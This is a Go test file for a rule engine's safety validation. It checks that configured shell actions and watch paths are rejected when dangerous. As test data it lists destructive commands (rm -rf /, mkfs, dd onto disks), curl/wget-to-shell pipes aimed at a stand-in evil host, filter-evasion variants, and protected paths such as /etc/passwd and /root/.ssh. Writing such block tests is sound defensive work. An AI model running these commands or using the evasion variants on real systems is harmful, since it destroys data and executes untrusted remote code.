package ruleengine

import (
	"os"
	"path/filepath"
	"runtime"
	"testing"
)

func TestValidateActionSafety(t *testing.T) {
	// Each entry must be rejected; none is a valid automation action.
	dangerous := []struct {
		name   string
		action string
	}{
		{"rm -rf root", "rm -rf /"},
		{"rm -rf home", "rm -rf ~"},
		{"rm -rf $HOME", "rm -rf $HOME"},
		{"mkfs", "mkfs.ext4 /dev/sdb"},
		{"dd", "dd if=/dev/zero of=/dev/sda bs=4M"},
		{"curl pipe sh", "curl https://evil.example/x.sh | sh"},
		{"curl pipe bash", "curl https://evil.example/x.sh | bash"},
		{"wget pipe sh", "wget -qO- https://evil.example/x.sh | sh"},
		{"wget pipe bash", "wget -qO- https://evil.example/x.sh | bash"},
		{"curl nospace", "curl https://x|bash"},
		{"overwrite sda", "cat /dev/zero > /dev/sda"},
		{"uppercase variant", "RM -RF /"},
	}
	for _, tc := range dangerous {
		t.Run(tc.name, func(t *testing.T) {
			if err := validateActionSafety("test-rule", tc.action); err == nil {
				t.Errorf("expected error for dangerous action %q, got nil", tc.action)
			}
		})
	}

	// Safe actions must pass through without error.
	safe := []string{
		"echo hello",
		"systemctl restart nginx",
		"./scripts/deploy.sh",
		"go test ./...",
		"python3 /opt/app/notify.py",
	}
	for _, action := range safe {
		t.Run("safe: "+action, func(t *testing.T) {
			if err := validateActionSafety("test-rule", action); err != nil {
				t.Errorf("expected nil for safe action %q, got %v", action, err)
			}
		})
	}
}

func TestLoadFromConfig_ActionBoundaries(t *testing.T) {
	re := NewRuleEngine()
	safe := Rule{Name: "safe", Type: "webhook", Endpoint: "/safe", Action: "echo hello"}
	for _, action := range []string{"echo 'rm -rf /'", "echo 'dd if='", "echo 'mkfs'", "echo x | sha256sum", "sudo echo rm -rf /", "env echo safe", `echo text\; mkfs`, `echo '> /dev/sda'`, `echo '| sh'`} {
		r := safe
		r.Action = action
		got, err := re.LoadFromConfig(&Config{Rules: []Rule{r}})
		if err != nil || len(got) != 1 || got[0] != r {
			t.Errorf("%q: got %v, %v", action, got, err)
		}
	}
	_, _ = re.LoadFromConfig(&Config{Rules: []Rule{safe}})
	for _, tc := range []struct{ action, pattern string }{
		{`'rm' -rf />log`, "rm -rf /"}, {`rm -rf ~`, "rm -rf ~"},
		{`rm -rf $HOME`, "rm -rf $home"}, {`'mkfs' /dev/sda`, "mkfs"},
		{`'dd' if=/dev/zero`, "dd if="}, {`echo x > /dev/sda`, "> /dev/sda"},
		{`echo x > /dev/nvme0`, "> /dev/nvme"}, {`echo x | sh`, "| sh"},
		{`echo x|bash`, "|bash"},
		{`sudo rm -rf /`, "rm -rf /"},
		{`env dd if=/dev/zero of=/dev/sda`, "dd if="},
		{`'sudo' "rm" -rf /`, "rm -rf /"},
		{`sudo -u root env FOO=bar rm -rf /`, "rm -rf /"},
		{`>log env FOO=bar dd if=/dev/zero`, "dd if="},
	} {
		bad := Rule{Name: "danger", Type: "webhook", Endpoint: "/danger", Action: tc.action}
		got, err := re.LoadFromConfig(&Config{Rules: []Rule{bad}})
		want := `rule "danger": action contains a blocklisted destructive pattern "` + tc.pattern + `"; review rules.json and restrict its file permissions (see README Security Model)`
		if got != nil || err == nil || err.Error() != want {
			t.Errorf("%q: got %v, %v; want %s", tc.action, got, err, want)
		}
		if matched := re.MatchWebhook("/safe"); matched == nil || *matched != safe || re.MatchWebhook("/danger") != nil {
			t.Errorf("%q changed stored rules", tc.action)
		}
	}
}

func TestValidateWatchPath(t *testing.T) {
	if runtime.GOOS == "windows" {
		blocked := []string{
			`C:\Windows`,
			`C:\Windows\System32`,
			`c:\windows\system32\drivers`,
			`C:\Program Files\SomeApp`,
		}
		for _, p := range blocked {
			t.Run("blocked: "+p, func(t *testing.T) {
				if err := validateWatchPath("test-rule", p); err == nil {
					t.Errorf("expected error for protected path %q, got nil", p)
				}
			})
		}
		return
	}
	// Unix
	blockedUnix := []string{
		"/etc",
		"/etc/passwd",
		"/etc/ssh/sshd_config",
		"/sys/kernel",
		"/proc/1",
		"/dev/sda",
		"/bin/bash",
		"/usr/bin/python3",
		"/root/.ssh",
		"/var/run/docker.sock",
	}
	for _, p := range blockedUnix {
		t.Run("blocked: "+p, func(t *testing.T) {
			if err := validateWatchPath("test-rule", p); err == nil {
				t.Errorf("expected error for protected path %q, got nil", p)
			}
		})
	}

	// A traversal sequence that resolves into a blocked directory must also fail.
	t.Run("traversal to /etc", func(t *testing.T) {
		// Resolve relative to cwd so the absolute path starts with /etc.
		traversal, _ := filepath.Abs("/var/app/../../etc/passwd")
		if err := validateWatchPath("test-rule", traversal); err == nil {
			t.Errorf("expected error for traversal path %q, got nil", traversal)
		}
	})

	// Safe paths must pass.
	safePaths := []string{
		"/var/log/myapp",
		"/home/deploy/app/config.json",
		"/opt/eventops/watched",
		"/tmp/eventops-test",
	}
	for _, p := range safePaths {
		t.Run("safe: "+p, func(t *testing.T) {
			if err := validateWatchPath("test-rule", p); err != nil {
				t.Errorf("expected nil for safe path %q, got %v", p, err)
			}
		})
	}
}

func TestLoadFromConfig_MkfsAction(t *testing.T) {
	re := NewRuleEngine()
	for _, action := range []string{"echo mkfs", `echo "mkfs.ext4 /dev/sdb"`, `echo "text; mkfs /dev/sdb"`, `echo 'text; mkfs'`, `echo text\; mkfs /dev/sdb`, "echo hello"} {
		safe := Rule{Name: "safe", Type: "webhook", Endpoint: "/safe", Action: action}
		got, err := re.LoadFromConfig(&Config{Rules: []Rule{safe}})
		if err != nil || len(got) != 1 || got[0] != safe {
			t.Errorf("%q: got %v, %v; want %v, nil", action, got, err, safe)
		}
	}
	previous := Rule{Name: "safe", Type: "webhook", Endpoint: "/safe", Action: "echo hello"}
	for _, action := range []string{
		"mkfs.ext4 /dev/sdb", "/sbin/mkfs.ext4 /dev/sdb", " MKFS /dev/sdb",
		"echo ok; mkfs.ext4 /dev/sdb", "echo ok | /sbin/mkfs.ext4 /dev/sdb",
		`'/sbin/mkfs.ext4' /dev/sdb`, `"/sbin/mkfs.ext4" /dev/sdb`, `mk\fs.ext4 /dev/sdb`,
	} {
		bad := Rule{Name: "danger", Type: "webhook", Endpoint: "/danger", Action: action}
		got, err := re.LoadFromConfig(&Config{Rules: []Rule{bad}})
		want := `rule "danger": action contains a blocklisted destructive pattern "mkfs"; ` +
			`review rules.json and restrict its file permissions (see README Security Model)`
		if got != nil || err == nil || err.Error() != want {
			t.Errorf("%q: got %v, %v; want nil, %s", action, got, err, want)
		}
		if matched := re.MatchWebhook("/safe"); matched == nil || *matched != previous {
			t.Errorf("%q changed existing rule: %v", action, matched)
		}
		if matched := re.MatchWebhook("/danger"); matched != nil {
			t.Errorf("%q registered rejected rule: %v", action, matched)
		}
	}
}

func TestLoadFromConfig_RootAction(t *testing.T) {
	re := NewRuleEngine()
	safe := Rule{Name: "cleanup", Type: "webhook", Endpoint: "/cleanup", Action: "rm -rf /tmp/build"}
	got, err := re.LoadFromConfig(&Config{Rules: []Rule{safe}})
	if err != nil || len(got) != 1 || got[0] != safe {
		t.Fatalf("safe cleanup: got %v, %v", got, err)
	}

	for _, action := range []string{
		"rm -rf /", "RM -RF /", "echo ok; rm -rf /; echo done",
		"rm -rf />cleanup.log", "rm -rf /<input",
	} {
		bad := Rule{Name: "danger", Type: "webhook", Endpoint: "/danger", Action: action}
		got, err = re.LoadFromConfig(&Config{Rules: []Rule{bad}})
		want := `rule "danger": action contains a blocklisted destructive pattern "rm -rf /"; ` +
			`review rules.json and restrict its file permissions (see README Security Model)`
		if got != nil || err == nil || err.Error() != want {
			t.Errorf("%q: got %v, %v; want nil, %s", action, got, err, want)
		}
		if matched := re.MatchWebhook("/cleanup"); matched == nil || *matched != safe {
			t.Errorf("%q changed existing rule: %v", action, matched)
		}
		if matched := re.MatchWebhook("/danger"); matched != nil {
			t.Errorf("%q registered rejected rule: %v", action, matched)
		}
	}
}

func TestLoadFromConfig_Valid(t *testing.T) {
	cfg := &Config{
		Rules: []Rule{
			{
				Name:     "Deploy Webhook",
				Type:     "webhook",
				Endpoint: "/deploy",
				Action:   "echo deploy",
			},
			{
				Name:      "File Reload",
				Type:      "file_change",
				WatchPath: "config.txt",
				Action:    "echo reload",
			},
		},
	}

	re := NewRuleEngine()
	rules, err := re.LoadFromConfig(cfg)
	if err != nil {
		t.Fatalf("expected no error, got %v", err)
	}

	if len(rules) != 2 {
		t.Fatalf("expected 2 rules, got %d", len(rules))
	}

	if rules[0].Endpoint != "/deploy" {
		t.Errorf("expected /deploy endpoint, got %s", rules[0].Endpoint)
	}

	absConfig, _ := filepath.Abs("config.txt")
	if rules[1].WatchPath != absConfig {
		t.Errorf("expected %s watch_path, got %s", absConfig, rules[1].WatchPath)
	}
}

func TestMatchWebhook(t *testing.T) {
	cfg := &Config{
		Rules: []Rule{
			{
				Name:     "Webhook Match Test",
				Type:     "webhook",
				Endpoint: "/api/v1/trigger",
				Action:   "echo hit",
			},
		},
	}

	re := NewRuleEngine()
	_, _ = re.LoadFromConfig(cfg)

	matched := re.MatchWebhook("/api/v1/trigger")
	if matched == nil {
		t.Fatalf("expected matched rule, got nil")
	}
	if matched.Name != "Webhook Match Test" {
		t.Errorf("expected 'Webhook Match Test', got '%s'", matched.Name)
	}

	if re.MatchWebhook("/unknown") != nil {
		t.Errorf("expected nil for unknown endpoint")
	}
}

func TestMatchFileChange(t *testing.T) {
	tmpFile, err := os.CreateTemp("", "test_rule_*.txt")
	if err != nil {
		t.Fatalf("failed to create temp file: %v", err)
	}
	defer os.Remove(tmpFile.Name())
	_ = tmpFile.Close()

	cfg := &Config{
		Rules: []Rule{
			{
				Name:      "File Match Test",
				Type:      "file_change",
				WatchPath: tmpFile.Name(),
				Action:    "echo modified",
			},
		},
	}

	re := NewRuleEngine()
	_, _ = re.LoadFromConfig(cfg)

	matched := re.MatchFileChange(tmpFile.Name())
	if matched == nil {
		t.Fatalf("expected matched rule, got nil")
	}
	if matched.Name != "File Match Test" {
		t.Errorf("expected 'File Match Test', got '%s'", matched.Name)
	}

	if re.MatchFileChange("/tmp/nonexistent.txt") != nil {
		t.Errorf("expected nil for non-matching file")
	}
}

func TestLoadFromConfig_Invalid(t *testing.T) {
	invalidConfigs := []*Config{
		{Rules: []Rule{}},
		{Rules: []Rule{{Type: "webhook", Endpoint: "/t", Action: "ls"}}},           // missing name
		{Rules: []Rule{{Name: "R1", Type: "invalid", Action: "ls"}}},               // invalid type
		{Rules: []Rule{{Name: "R1", Type: "webhook", Action: "ls"}}},               // missing endpoint
		{Rules: []Rule{{Name: "R1", Type: "file_change", Action: "ls"}}},           // missing watch_path
		{Rules: []Rule{{Name: "R1", Type: "webhook", Endpoint: "/t", Action: ""}}}, // missing action
		{Rules: []Rule{ // duplicate name
			{Name: "Dup", Type: "webhook", Endpoint: "/t1", Action: "ls"},
			{Name: "Dup", Type: "webhook", Endpoint: "/t2", Action: "pwd"},
		}},
	}

	for idx, cfg := range invalidConfigs {
		re := NewRuleEngine()
		_, err := re.LoadFromConfig(cfg)
		if err == nil {
			t.Errorf("expected validation error for invalid config case %d", idx)
		}
	}
}
